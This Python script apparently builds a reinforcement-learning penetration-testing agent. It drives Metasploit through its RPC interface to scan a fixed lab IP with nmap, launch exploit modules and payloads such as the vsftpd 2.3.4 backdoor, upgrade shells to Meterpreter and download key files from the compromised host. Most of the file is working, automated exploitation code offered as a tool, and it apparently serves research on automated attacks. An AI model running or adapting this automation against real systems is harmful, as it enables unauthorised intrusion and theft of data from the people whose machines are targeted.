#!/bin/env python
# -*- coding: utf-8 -*-
import codecs
import configparser
import copy
import http.client
import json
import os.path
import sys
import time
import msgpack
import re
from datetime import datetime

import numpy as np
from bs4 import BeautifulSoup


class Metasploit:
    def __init__(self, config):
        self.server_host = config.server_host
        self.server_port = config.server_port
        self.username = config.username
        self.password = config.password
        self.data_path = config.data_path

        self.localhost = config.localhost
        self.localport = config.localport
        # self.proxy_host = self.configure['Metasploit']['proxy_host']
        # self.proxy_port = int(self.configure['Metasploit']['proxy_port'])

        self.nmap_command = config.nmap_command
        self.nmap_timeout = config.nmap_timeout

        self.authenticity_token = ''
        self.authenticated = False
        self.url = config.url
        self.header = config.header
        self.timeout = config.timeout
        self.max_retries = config.max_retries
        self.client = None
        self.init_client()

        self.report_date_format = config.report_date_format

    def init_client(self):
        self.__connect()
        self.__login()
        self.__get_console()

    def __connect(self):
        self.client = http.client.HTTPConnection(self.server_host, self.server_port)

    def __login(self):
        ret = self.call('auth.login', [self.username, self.password])
        try:
            if ret.get(b'result') == b'success':
                self.authenticated = True
                self.authenticity_token = ret.get(b'token')
                return True
            else:
                print_message(FAIL, 'MsfRPC: Authentication failed.')
                exit(1)
        except Exception as e:
            print_exception(e, 'Failed: auth.login')
            exit(1)

    def __get_console(self):
        # Create a console.
        ret = self.call('console.create', [])
        try:
            self.console_id = ret.get(b'id')
            _ = self.call('console.read', [self.console_id])
        except Exception as err:
            print_exception(err, 'Failed: console.create')
            exit(1)

    def execute_nmap(self, target_ip, nmap_output_route):
        if isinstance(nmap_output_route, bytes):
            nmap_output_route = nmap_output_route.decode('utf-8')
        if os.path.exists(nmap_output_route) is False:
            # Execute Nmap.
            nmap_command = 'nmap -p0-65535 -T5 -Pn -sV -sT -O --min-rate 1000 -oX ' + nmap_output_route + ' ' + target_ip + '\n'
            print_message(NOTE, 'Execute Nmap against {}'.format(target_ip))
            print_message(OK, '{}'.format(nmap_command))
            _ = self.execute(nmap_command)
        else:
            print_message(NOTE, "alreay nmap: from {}".format(nmap_output_route))

    def get_target_compatible_payload_list(self, module_name, target_num):
        ret = self.call('module.target_compatible_payloads', [module_name, target_num])
        try:
            byte_list = ret[b'payloads']
            string_list = []
            for module in byte_list:
                string_list.append(module.decode('utf-8'))
            return string_list
        except Exception as e:
            print_exception(e, 'Failed: module.target_compatible_payloads.')
            return []

    def get_module_options(self, module_type, module_name):
        return self.call('module.options', [module_type, module_name])

    def execute_module(self, module_type, module_name, options):
        ret = self.call('module.execute', [module_type, module_name, options])
        try:
            job_id = ret[b'job_id']
            uuid = ret[b'uuid'].decode('utf-8')
            return job_id, uuid
        except Exception as e:
            if ret[b'error_code'] == 401:
                self.__login()
            else:
                print_exception(e, 'Failed: module.execute.')
                exit(1)

    def stop_meterpreter_session(self, session_id):
        _ = self.call('session.meterpreter_session_detach', [str(session_id)])

    # Execute shell.
    def execute_shell(self, session_id, cmd):
        ret = self.call('session.shell_write', [str(session_id), cmd])
        try:
            return ret[b'write_count'].decode('utf-8')
        except Exception as e:
            print_exception(e, 'Failed: {}'.format(cmd))
            return 'Failed'

    def get_job_list(self):
        jobs = self.call('job.list', [])
        try:
            byte_list = jobs.keys()
            job_list = []
            for job_id in byte_list:
                job_list.append(int(job_id.decode('utf-8')))
            return job_list
        except Exception as e:
            print_exception(e, 'Failed: job.list.')
            return []

    # Get job detail information.
    def get_job_info(self, job_id):
        return self.call('job.info', [job_id])

    # Stop job.
    def stop_job(self, job_id):
        return self.call('job.stop', [job_id])

    # Get session list.
    def get_session_list(self):
        return self.call('session.list', [])

    # Stop session.
    def stop_session(self, session_id):
        _ = self.call('session.stop', [str(session_id)])

    def get_shell_result(self, session_id, read_pointer):
        ret = self.call('session.shell_read', [str(session_id), read_pointer])
        try:
            data = ret[b'data'].decode('utf-8')
            return data
        except Exception as e:
            print_exception(e, 'Failed: session.shell_read.')
            return 'Failed'

    def execute_meterpreter(self, session_id, cmd):
        ret = self.call('session.meterpreter_write', [str(session_id), cmd])
        try:
            return ret[b'result'].decode('utf-8')
        except Exception as e:
            print_exception(e, 'Failed: {}'.format(cmd))
            return 'Failed'

    def execute_meterpreter_run_single(self, session_id, cmd):
        ret = self.call('session.meterpreter_run_single', [str(session_id), cmd])
        try:
            return ret[b'result'].decode('utf-8')
        except Exception as e:
            print_exception(e, 'Failed: {}'.format(cmd))
            return 'Failed'

    def get_meterpreter_result(self, session_id):
        ret = self.call('session.meterpreter_read', [str(session_id)])
        try:
            return ret[b'data'].decode('utf-8')
        except Exception as e:
            self.util.print_exception(e, 'Failed: session.meterpreter_read')
            return None

    def upgrade_shell(self, session_id, lhost, lport):
        meterpreter = 0
        ret = self.call('session.shell_upgrade', [str(session_id), lhost, lport])
        try:
            if ret[b'result'].decode('utf-8') == 'success':
                ret2 = self.get_session_list()
                for i in ret2.keys():
                    if ret2[i][b'desc'] == b'Meterpreter':
                        meterpreter = i
                        print_message('ok','get meterpreter by upgrade shell{}'.format(session_id))
                        break
        except Exception as e:
            print_exception(e, 'Failed: session.shell_upgrade')
        return meterpreter

    # Stop session.
    def stop_session(self, session_id):
        _ = self.call('session.stop', [str(session_id)])

    # Stop meterpreter session.
    def stop_meterpreter_session(self, session_id):
        _ = self.call('session.meterpreter_session_detach', [str(session_id)])

    def check_running_module(self, job_id, uuid):
        # Waiting job to finish.
        time_count = 0
        while True:
            job_id_list = self.get_job_list()
            if job_id in job_id_list:
                time.sleep(0.5)
            else:
                return True
            if self.timeout == time_count:
                self.client.stop_job(str(job_id))
                print_message(WARNING, 'Timeout: job_id={}, uuid={}'.format(job_id, uuid))
                return False
            time_count += 1

    def post_exploit(self):

        pass

    def execute(self, command, time_out=150):
        param_list = [self.console_id, command]
        print_message(OK, 'execute command: {}'.format(command.rstrip('\n')))
        _ = self.call('console.write', param_list)
        b_result = b''
        result = ''
        time_count = 0
        ret = self.call('console.read', [self.console_id])
        b_result = b_result + ret.get(b'data')
        busy_status = ret.get(b'busy')
        while busy_status:
            time.sleep(3)
            ret = self.call('console.read', [self.console_id])
            b_result = b_result + ret.get(b'data')
            try:
                if time_out == time_count:
                    self.terminate()
                    print_message(OK, 'Timeout   : {}'.format(param_list))
                    print_message(OK, 'End time  : {}'.format(get_current_date(self.report_date_format)))
                    break
                busy_status = ret.get(b'busy')
            except Exception as e:
                print_exception(e, 'Failed: {}'.format(param_list))
                time_count += 1
        try:
            result = b_result.decode('utf-8')
        except Exception as e:
            print_exception(e, 'Failed: {}'.format(param_list))
        return result

    def call(self, meth, options):
        packed_options = copy.deepcopy(options)
        if meth != 'auth.login':
            packed_options.insert(0, self.authenticity_token)
        packed_options.insert(0, meth)
        params = msgpack.packb(packed_options)
        resp = ''
        retry_count = 0
        while True:
            try:
                self.client.request("POST", self.url, params, self.header)
                resp = self.client.getresponse()
                if resp.status == 200:
                    break
            except Exception as err:
                retry_count += 1
                time.sleep(3)
                if self.max_retries == retry_count:
                    print_exception(err, 'Retry count is over.')
                    exit(1)
                print_message(WARNING, '{}/{} Retry "{}" call. reason: {}'.format(
                    retry_count, self.max_retries, meth, err))
                # reconnect
                self.__connect()
        result = msgpack.unpackb(resp.read())
        if 'error' not in result.keys():
            return result
        else:
            if b'error_message' in result.keys():
                if result[b'error_message'] == b'Invalid Authentication Token':
                    self.__login()
                    return self.call(meth, options)

    def terminate(self):
        self.call('console.session_kill', [self.console_id])
        self._logout()
        pass

    def _logout(self):
        ret = self.call('auth.logout', [])
        if b'result' in ret.keys():
            if ret.get(b'result') == b'success':
                self.authenticated = False
                self.authenticity_token = ''

    def read(self):
        return self.call('console.read', [self.console_id])


# Printing colors.
OK_BLUE = '\033[94m'  # [*]
NOTE_GREEN = '\033[92m'  # [+]
FAIL_RED = '\033[91m'  # [-]
WARN_YELLOW = '\033[93m'  # [!]
ENDC = '\033[0m'
PRINT_OK = OK_BLUE + '[+]' + ENDC
PRINT_NOTE = NOTE_GREEN + '[*]' + ENDC
PRINT_FAIL = FAIL_RED + '[-]' + ENDC
PRINT_WARN = WARN_YELLOW + '[!]' + ENDC

# Type of printing.
OK = 'ok'  # [*]
NOTE = 'note'  # [+]
FAIL = 'fail'  # [-]
WARNING = 'warn'  # [!]
NONE = 'none'  # No label.


def cutting_strings(pattern, target):
    return re.findall(pattern, target)


def print_message(type, msg):
    if type == NOTE:
        print(PRINT_NOTE + ' ' + msg)
    elif type == FAIL:
        print(PRINT_FAIL + ' ' + msg)
    elif type == WARNING:
        print(PRINT_WARN + ' ' + msg)
    elif type == NONE:
        print(NOTE_GREEN + msg + ENDC)
    else:
        print(PRINT_OK + ' ' + msg)


def print_exception(e, message):
    print_message(WARNING, 'type:{}'.format(type(e)))
    print_message(WARNING, 'args:{}'.format(e.args))
    print_message(WARNING, '{}'.format(e))
    print_message(WARNING, message)


def get_current_date(indicate_format):
    return datetime.now().strftime(indicate_format)


class Config:
    def __init__(self):
        self.now_path = os.path.dirname(os.path.abspath(__file__))
        self.source_path = os.path.join(self.now_path, 'sources')
        self.data_path = os.path.join(self.now_path, 'data')
        os.makedirs(self.source_path, exist_ok=True)
        os.makedirs(self.data_path, exist_ok=True)
        self.configure = configparser.ConfigParser()
        try:
            self.configure.read(os.path.join(self.source_path, 'config.ini'))
        except FileExistsError as e:
            print_message(FAIL, 'need config.ini')
            sys.exit(1)

        self.server_host = self.configure['Metasploit']['server_host']
        self.server_port = int(self.configure['Metasploit']['server_port'])
        self.username = self.configure['Metasploit']['username']
        self.password = self.configure['Metasploit']['password']

        self.localhost = self.server_host
        self.localport = int(self.configure['Metasploit']['localport'])
        # self.proxy_host = self.configure['Metasploit']['proxy_host']
        # self.proxy_port = int(self.configure['Metasploit']['proxy_port'])

        self.nmap_save_file = self.configure['Nmap']['nmap_save_file']
        self.nmap_command = self.configure['Nmap']['nmap_command']
        self.nmap_timeout = self.configure['Nmap']['nmap_timeout']

        self.url = "/api/"
        self.header = {"Content-type": "binary/message-pack"}
        self.timeout = self.configure['Metasploit']['timeout']
        self.max_retries = int(self.configure['Metasploit']['max_retries'])

        self.report_date_format = str(self.configure['Report']['date_format'])
        self.os_name_list = (self.configure['Identify']['os_name']).split('|')
        self.product_list = (self.configure['Identify']['product']).split('|')


class Environment:
    def __init__(self, target_ip):
        self.config = Config()
        self.metasploit = Metasploit(self.config)
        self.exploit_list = self.load_exploit_list()
        self.payload_list = self.load_payload_list()
        self.exploit_config = self.load_exploit_config()
        self.target = target_ip

        # whether you need intelligence gather
        self.num_need_intelligence = 2
        # nmap ,identify_port,use exploit module, upgrade_shell, download
        self.num_state_actionType = 5
        self.num_state_exploit = len(self.exploit_list)
        self.num_state_payload = len(self.payload_list)

        # none,windows and linux
        self.os_type = STATE_NO_OS
        self.num_state_os = 3

        # some
        self.num_state_product = 2

        # none shell meterpreter
        self.num_state_shell = 3

        self.state_space = [self.num_need_intelligence, self.num_state_os, self.num_state_product,
                            self.num_state_shell]

        self.action_space = [self.num_state_actionType, self.num_state_exploit, self.num_state_payload]
        self.q_space = self.state_space + self.action_space

        self.nmap_output_route = os.path.join(os.path.join(self.config.data_path, '../..'),
                                              self.config.nmap_save_file.replace('target', target_ip))
        self.port_info_list = []
        self.target_os = []
        self.port_check_idx = 0
        self.now_check_port = 0
        self.shell = 0
        self.meterpreter = 0
        self.shell_type = STATE_NO_SHELL
        self.nmap_result_cache = ''

    def reset_state(self):
        self.close_sessions()
        self.port_info_list = []
        self.meterpreter = 0
        self.shell_type = STATE_NO_SHELL
        self.shell = 0
        return (STATE_NEED_INTELLIGENCE_TRUE, STATE_NO_OS, STATE_NO_PRODUCT, STATE_NO_SHELL)

    def close_sessions(self):
        sessions = self.metasploit.get_session_list()
        for i in sessions.keys():
            if sessions[i][b'desc'] == b'Meterpreter':
                self.metasploit.stop_meterpreter_session(i)
                self.metasploit.execute('sessions -K '+str(i)+'\n')
            #elif sessions[i][b'desc'] == b'Command shell':
            #    self.metasploit.stop_session(i)

    # return: next_state, reward, done
    # TODO
    def step(self, action, current_state):
        next_state, reward, done = None, None, None
        action_type = action[ACTION_TYPE]
        # execute nmap
        if action_type == EXECUTE_NMAP:
            self.metasploit.execute_nmap(self.target, self.nmap_output_route)
            done = False
            if current_state[0] == STATE_NEED_INTELLIGENCE_TRUE:
                reward = 1
                next_state = (
                    STATE_NEED_INTELLIGENCE_FALSE, current_state[LOCATION_OS_TYPE], current_state[LOCATION_PRODUCT],
                    current_state[LOCATION_SHELL_TYPE])
            else:
                reward = -1
                next_state = current_state

        # identify port
        elif action_type == IDENTIFY_PORT:
            done = False
            reward = -1
            if current_state[0] == STATE_NEED_INTELLIGENCE_FALSE:
                if len(self.port_info_list) == 0:
                    osname, self.port_info_list = self.identify_port(self.nmap_output_route)
                    if len(self.port_info_list) != 0:
                        reward = 5
                    if self.os_type == STATE_NO_OS:
                        for idx, os in enumerate(self.config.os_name_list):
                            if os == osname:
                                self.os_type = idx
                                break
                if self.now_check_port + 2 < len(self.config.product_list):
                    for idx, product in enumerate(self.config.product_list):
                        for port_info in self.port_info_list:
                            if product in port_info[0]:
                                self.now_check_port = idx

            next_state = (current_state[LOCATION_NEED_INTELLIGENCE], self.os_type, self.now_check_port,
                          current_state[LOCATION_SHELL_TYPE])

        elif action_type == UPGRADE_SHELL:
            reward = -1
            done = False
            if self.shell != 0 and self.meterpreter == 0:
                self.meterpreter = self.metasploit.upgrade_shell(self.shell, self.config.localhost,
                                                                 self.config.localport)
                if self.meterpreter != 0:
                    reward = 20
                    self.shell_type = STATE_METERPRETER
            next_state = (
                current_state[LOCATION_NEED_INTELLIGENCE], current_state[LOCATION_OS_TYPE],
                current_state[LOCATION_PRODUCT],
                self.shell_type)
        elif action_type == EXPLOIT:
            done = False
            reward = -5
            exploit_module = self.exploit_list[action[1]]
            payload_module = self.payload_list[action[2]]

            session_id, session_type = self.execute_exploit(exploit_module, payload_module)
            if self.shell_type == STATE_NO_SHELL:
                if session_type == STATE_METERPRETER:
                    reward = 20
                    self.shell_type = STATE_METERPRETER
                elif session_type == STATE_SHELL:
                    reward = 5
                    self.shell_type = STATE_SHELL
            elif self.shell_type == STATE_SHELL:
                if session_type == STATE_METERPRETER:
                    reward = 20
            if session_type == STATE_SHELL:
                self.shell = session_id
            elif session_type == STATE_METERPRETER:
                self.meterpreter = session_id
            next_state = (
                current_state[LOCATION_NEED_INTELLIGENCE], current_state[LOCATION_OS_TYPE],
                current_state[LOCATION_PRODUCT],
                self.shell_type)
        elif action_type == DOWNLOAD:
            reward = -1
            done = False
            flag = self.download()
            if flag:
                reward = 100
                done = True
            next_state = current_state
        return next_state, reward, done

    def load_exploit_list(self):
        exploit_list = []
        exploit_list_file = os.path.join(self.config.source_path, 'exploit_list.csv')
        if os.path.exists(exploit_list_file) is False:
            print_message(FAIL, 'NO module is available,check FledgePath/sources/exploit_list.csv file')
        else:
            # Get exploit module list from local file.
            print_message(OK, 'Loaded exploit list from : {}'.format(exploit_list_file))
            fin = codecs.open(exploit_list_file, 'r', 'utf-8')
            for item in fin:
                exploit_list.append(item.rstrip('\n'))
            fin.close()
        return exploit_list

    def load_exploit_config(self):
        exploit_config = {}
        exploit_config_file = os.path.join(self.config.source_path, 'exploit_config.json')
        if os.path.exists(exploit_config_file) is False:
            for i, module in enumerate(self.exploit_list):
                temp_target_tree = {'targets': []}
                temp_tree = {}
                use_cmd = 'use exploit/' + module + '\n'
                _ = self.metasploit.execute(use_cmd)

                # Get target.
                show_cmd = 'show targets\n'
                time_count = 0
                target_info = self.metasploit.execute(show_cmd)
                target_list = cutting_strings(r'\s*([0-9]{1,3}) .*[a-z|A-Z|0-9].*[\r\n]', target_info)
                for target in target_list:
                    # Get payload list.
                    payload_list = self.metasploit.get_target_compatible_payload_list(module, int(target))
                    temp_tree[target] = payload_list

                # Get options.
                options = self.metasploit.get_module_options('exploit', module)
                key_list = options.keys()
                option = {}
                for key in key_list:
                    sub_option = {}
                    sub_key_list = options[key].keys()
                    for sub_key in sub_key_list:
                        if isinstance(options[key][sub_key], list):
                            end_option = []
                            for end_key in options[key][sub_key]:
                                end_option.append(end_key.decode('utf-8'))
                            sub_option[sub_key.decode('utf-8')] = end_option
                        else:
                            end_option = {}
                            if isinstance(options[key][sub_key], bytes):
                                sub_option[sub_key.decode('utf-8')] = options[key][sub_key].decode('utf-8')
                            else:
                                sub_option[sub_key.decode('utf-8')] = options[key][sub_key]

                    # User specify.
                    sub_option['user_specify'] = ""
                    option[key.decode('utf-8')] = sub_option

                # Add payloads and targets to exploit tree.
                temp_target_tree['target_list'] = target_list
                temp_target_tree['targets'] = temp_tree
                temp_target_tree['options'] = option
                exploit_config[module] = temp_target_tree
                # Output processing status to console.
                print_message(OK, '{}/{} exploit:{}, targets:{}'.format(str(i + 1),
                                                                        len(self.exploit_list),
                                                                        module,
                                                                        len(target_list)))

            # Save exploit tree to local file.
            with codecs.open(exploit_config_file, 'w', 'utf-8') as fout:
                json.dump(exploit_config, fout, indent=4)
                fout.close()
                print_message(OK, 'Saved exploit tree.')
        else:
            # Get exploit tree from local file.
            local_file = os.path.join(self.config.source_path, 'exploit_config.json')
            print_message(OK, 'Loaded exploit config from : {}'.format(local_file))
            with codecs.open(local_file, 'r', 'utf-8') as fin:
                exploit_config = json.loads(fin.read().replace('\0', ''))
                fin.close()
        return exploit_config

    def load_payload_list(self):
        payload_list = []
        payload_list_file = os.path.join(self.config.source_path, 'payload_list.csv')
        if os.path.exists(payload_list_file) is False:
            print_message(FAIL, 'NO payload available, check FledgePath/sources/payload_list.csv file')

        else:
            # Get payload module list from local file.
            print_message(OK, 'Loaded payload list from : {}'.format(payload_list_file))
            with codecs.open(payload_list_file, 'r', 'utf-8') as fin:
                for item in fin:
                    payload_list.append(item.rstrip('\n'))
            payload_list.append('default')
        return payload_list

    # return os_name,port_info_list
    def identify_port(self, nmap_file_path):
        print_message(NOTE, 'Get port list from {}.'.format(nmap_file_path))
        port_info_list = []
        os_name = 'unknown'
        if self.nmap_result_cache == '':
            if os.path.exists(nmap_file_path):
                _ = self.metasploit.read()
                cat_cmd = 'cat ' + nmap_file_path + '\n'
                self.nmap_result_cache = self.metasploit.execute(cat_cmd)
            else:
                print_message(FAIL, 'No nmap result file.')
        # load port information from XML file.
        bs = BeautifulSoup(self.nmap_result_cache, 'lxml')
        ports = bs.find_all('port')
        print_message(NOTE, 'Found {} ports.'.format(len(ports)))
        for idx, port in enumerate(ports):
            temp_info_list = [str(port.attrs['portid'])]

            temp_info = ''
            for obj_child in port.contents:
                if obj_child.name == 'service':
                    if 'product' in obj_child.attrs:
                        temp_info += obj_child.attrs['product'] + ' '
                    if 'version' in obj_child.attrs:
                        temp_info += obj_child.attrs['version'] + ' '
                    if 'extrainfo' in obj_child.attrs:
                        temp_info += obj_child.attrs['extrainfo']
            if temp_info != '':
                temp_info_list.append(temp_info)
            else:
                temp_info_list.append('unknown')

            port_info_list.append(temp_info_list)
            # Display getting port information.
            # print_message(OK, 'Getting {} port info: {}'.format(str(port.attrs['portid']),
            #                                                    port_info_list[idx]))

            if len(port_info_list) == 0:
                print_message(WARNING, 'No open port.')
                print_message(WARNING, 'Shutdown...')
                self.metasploit.terminate()
                exit(1)

            # Get OS name from XML file.
            some_os = bs.find_all('osmatch')
            for obj_os in some_os:
                for obj_child in obj_os.contents:
                    if obj_child.name == 'osclass' and 'osfamily' in obj_child.attrs:
                        os_name = (obj_child.attrs['osfamily']).lower()
                        break

        return os_name, port_info_list

    def download(self):
        if self.meterpreter != 0:
            result = self.metasploit.execute_meterpreter(self.meterpreter,
                                                'download /keys_imake /home/kali/Downloads/Penetration2\n')
            print(type(result))
            return True
        else:
            return False

    # try an execute_exploit action return session_id, session_type
    def execute_exploit(self, exploit_module, payload_module):
        print_message(NOTE, 'execute {},payload {}'.format(exploit_module, payload_module))
        Check, session, type = self.check_sessions(exploit_module, payload_module)
        if Check is False:
            options = self.exploit_config[exploit_module]['options']
            option = set_options(options, payload_module, self.target)
            job_id, uuid = self.metasploit.execute_module('exploit', exploit_module, option)
            if uuid is not None:
                # Check status of running module.
                _ = self.metasploit.check_running_module(job_id, uuid)
                _, session, type = self.check_sessions(exploit_module, payload_module, uuid=uuid)
        return session, type

    def check_sessions(self, exploit_module, payload_module, uuid=''):
        sessions = self.metasploit.get_session_list()
        if b'error' not in sessions.keys():
            key_list = sessions.keys()
            if len(key_list) != 0:
                for key in key_list:
                    via_exploit = sessions[key][b'via_exploit'].decode('utf-8')
                    exploit_uuid = sessions[key][b'exploit_uuid'].decode('utf-8')
                    if 'exploit/' + exploit_module == via_exploit:
                        if uuid == '' or uuid == exploit_uuid:
                            # Successfully of exploitation.
                            session_id = int(key)
                            session_type = sessions[key][b'type'].decode('utf-8')
                            print_message(OK, f'Exploit {exploit_module},get {session_type}')
                            type = STATE_NO_SHELL
                            if session_type == 'shell':
                                type = STATE_SHELL
                            elif session_type == 'meterpreter':
                                type = STATE_METERPRETER
                            return True,session_id, type
        return False, 0, STATE_NO_SHELL


class Agent:
    def __init__(self, target, state_space, action_space, env):
        self.env = env
        self.Q_chart = np.random.uniform(0, 5, size=(state_space + action_space))
        # initialize state,know nothing about the target except an ip
        self.state = (STATE_NEED_INTELLIGENCE_TRUE, STATE_NO_OS, STATE_NO_PRODUCT, STATE_NO_SHELL)
        self.action_space = action_space
        self.target = target

    def select_action(self):
        choice = np.random.rand()
        if choice> EPSILON:
            action = tuple([np.random.randint(0, s) for s in self.action_space])
        else:
            # need to find the max index
            action_ravel = np.argmax(self.Q_chart[self.state].ravel())
            action = tuple(np.unravel_index(action_ravel, self.action_space))
        return action, self.state

    def observe(self, action, next_state, reward, done):
        self.Q_chart[self.state][action] += ALPHA * (
                reward + GAMMA * np.max(self.Q_chart[next_state]) - self.Q_chart[self.state][action])
        self.state = next_state


# state segment
LOCATION_NEED_INTELLIGENCE = 0
LOCATION_OS_TYPE = 1
LOCATION_PRODUCT = 2
LOCATION_SHELL_TYPE = 3

# whether you need more info
STATE_NEED_INTELLIGENCE_TRUE = 1
STATE_NEED_INTELLIGENCE_FALSE = 0

# os types
STATE_NO_OS = 0
# PRODUCT_TYPE
# TODO
STATE_NO_PRODUCT = 0

# shell_type
STATE_NO_SHELL = 0
STATE_SHELL = 1
STATE_METERPRETER = 2

# actions constituent
ACTION_TYPE = 0
ACTION_EXPLOIT = 1
ACTION_PAYLOAD = 2

# action_type meaning
EXECUTE_NMAP = 0
IDENTIFY_PORT = 1
UPGRADE_SHELL = 2
EXPLOIT = 3
DOWNLOAD = 4

EPSILON = 0.8
ALPHA = 0.2
GAMMA = 0.8


def set_options(options, payload, target):
    key_list = options.keys()
    option = {}
    for key in key_list:
        if options[key]['required'] is True:
            sub_key_list = options[key].keys()
            if 'default' in sub_key_list:
                # If "user_specify" is not null, set "user_specify" value to the key.
                if options[key]['user_specify'] == '':
                    option[key] = options[key]['default']
                else:
                    option[key] = options[key]['user_specify']
            else:
                option[key] = '0'
    option['RHOST'] = target
    option['PAYLOAD'] = payload
    return option


def test():
    target = '192.168.201.130'
    env = Environment(target)
    action_space = env.action_space
    state_space = env.state_space
    print(action_space, '\n', state_space)
    current_state = [STATE_NEED_INTELLIGENCE_TRUE, STATE_NO_OS, STATE_NO_PRODUCT, STATE_NO_SHELL]
    action = [EXECUTE_NMAP, 0, 0]
    states, rewards, dones = env.step(action, current_state)
    action2 = []
    env.metasploit.execute_nmap(target, env.nmap_output_route)
    config = Config()
    msf = Metasploit(config)
    exploit_module = 'unix/ftp/vsftpd_234_backdoor'
    payload = 'cmd/unix/interact'
    payload ='default'
    os_name, port_info_list = env.identify_port(env.nmap_output_route)
    exploit_config = env.load_exploit_config()
    session_id, session_type = env.execute_exploit(exploit_module,payload)
    ret = msf.execute_shell(session_id, 'ls\n')
    ret0 = msf.get_shell_result(session_id, '')
    ret1 = msf.upgrade_shell(session_id, config.localhost, config.localport)
    ret2 = msf.get_session_list()
    element = None
    meterpreter = 0
    for i in ret2.keys():
        if ret2[i][b'desc'] == b'Meterpreter':
            meterpreter = i
            break
    ret4 = msf.execute_meterpreter(meterpreter, 'download /key /home/kali/Downloads/Penetration\n')
    print('yes')


NUM_EPISODES = 100


def run():
    target = '192.168.201.130'
    env = Environment(target)
    agent = Agent(target, env.state_space, env.action_space, env)
    total_reward = 0.0
    array = np.arange(0, NUM_EPISODES)
    max_try = 10

    for episode in range(NUM_EPISODES):
        agent.state = env.reset_state()  # 重置环境，获取初始状态
        done = False
        count = 0
        total_reward = 0
        while not done and count < max_try:
            # 选择动作
            action, current_state = agent.select_action()
            next_state, reward, done = env.step(action, current_state)
            agent.observe(action, next_state, reward, done)
            total_reward = total_reward + reward
            count = count + 1
        array[episode] = total_reward
        print_message(OK,f'episode: {episode} total_reward: {total_reward}')


if __name__ == '__main__':
    #test()
    run()
